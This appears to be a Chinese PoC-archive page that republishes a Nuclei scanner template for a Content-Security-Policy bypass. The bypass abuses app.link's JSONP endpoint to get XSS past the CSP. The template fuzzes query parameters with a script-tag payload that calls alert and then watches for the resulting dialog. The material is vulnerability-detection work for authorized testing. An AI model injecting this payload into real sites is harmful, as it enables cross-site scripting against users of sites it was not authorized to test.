---
title: 'app-link-csp-bypass: Content-Security-Policy Bypass - App Link'
cve: ''
severity: 中危
type: ''
vendor: ''
product: app-link
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/app-link-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/6x2EuqheJ3okG5uYse09uxJTv7ccPXAI64O7laxmYEUOPSfoyDzKqR9P-syj5jrc4MSVLBYGRHrE3thwoqrxIGcFSAHg29kpATcfRmxfZKdUGg
references:
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
---

# app-link-csp-bypass: Content-Security-Policy Bypass - App Link

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6x2EuqheJ3okG5uYse09uxJTv7ccPXAI64O7laxmYEUOPSfoyDzKqR9P-syj5jrc4MSVLBYGRHrE3thwoqrxIGcFSAHg29kpATcfRmxfZKdUGg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：app-link
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: app-link-csp-bypass

info:
  name: Content-Security-Policy Bypass - App Link
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,app-link,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "app.link"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: app_link_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://app.link/_r?sdk=web&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "app_link_csp_xss == true"
# digest: 4a0a00473045022069041adbfac453745e03f96985c5fec9d7244646a0e661939694e75c946237ad022100d9843f51535b1b453383023c0eecb4a88912d89887fa9c92710fcd6670fc6d5b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_app-link-csp-bypass-content-security-policy-bypass-app-link.yaml`](../../pocs/2025/2025_app-link-csp-bypass-content-security-policy-bypass-app-link.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/app-link-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
